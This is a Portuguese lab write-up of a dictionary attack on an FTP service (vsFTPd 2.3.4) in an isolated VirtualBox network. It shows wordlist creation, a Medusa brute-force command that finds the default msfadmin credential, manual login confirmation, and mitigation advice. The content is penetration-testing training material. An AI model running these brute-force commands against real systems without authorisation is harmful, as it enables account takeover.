# 🛡️ Análise de Autenticação em Serviço FTP (vsFTPd)

**Ambiente:** Laboratório Controlado (VirtualBox / Host-Only)  
**Alvo:** `192.168.56.101` | **Serviço:** FTP (vsFTPd 2.3.4)  
**Objetivo:** Avaliar a resiliência de credenciais contra ataques de força bruta e identificar falhas de política de senha.

---

## 📋 Resumo Executivo

| Parâmetro | Detalhe |
| :--- | :--- |
| **Status do Teste** | Concluído com sucesso |
| **Vulnerabilidade** | Credenciais fracas / Ausência de bloqueio de tentativas (Rate Limiting) |
| **Credencial Identificada** | `msfadmin` : `msfadmin` |
| **Severidade** | 🔴 Alta |

---

## 🔍 Passo a Passo Técnico

### 1. Reconhecimento e Conectividade
Verificação da interface de rede local (`eth0`) e teste de alcançabilidade com o host alvo.

```bash
# Verificando IP da máquina atacante
ip a

# Testando conectividade com o alvo
ping -c 3 192.168.56.101
```
> **Resultado:** O alvo respondeu com `0% de perda de pacotes` (TTL=64), confirmando comunicação ativa na rede interna.

---

### 2. Preparação das Wordlists
Criação de listas customizadas de usuários e senhas comuns para simular um ataque de dicionário.

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

---

### 3. Teste de Força Bruta (Medusa)
Execução da ferramenta **Medusa** utilizando 6 threads simultâneas contra o módulo `ftp`.

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

**Saída Relevante (Log Resumido):**
```text
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```
*(Dica visual: Em vez de colar todo o log gigante do terminal, destaque apenas a linha `[SUCCESS]` para facilitar a leitura).*

---

### 4. Validação de Acesso
Confirmação manual da credencial obtida conectando diretamente ao servidor FTP.

```bash
ftp 192.168.56.101
# Login: msfadmin / Pass: msfadmin
# Resposta: 230 Login successful.
```

---

## 🛠️ Recomendações de Mitigação

* **Política de Senhas Fortes:** Proibir senhas padrão ou idênticas ao nome de usuário.
* **Bloqueio de Tentativas (Fail2Ban):** Configurar bloqueio temporário de IP após múltiplas falhas consecutivas de login.
* **Protocolo Seguro:** Substituir o FTP tradicional (texto claro) por **SFTP** ou **FTPS** com autenticação baseada em chaves.
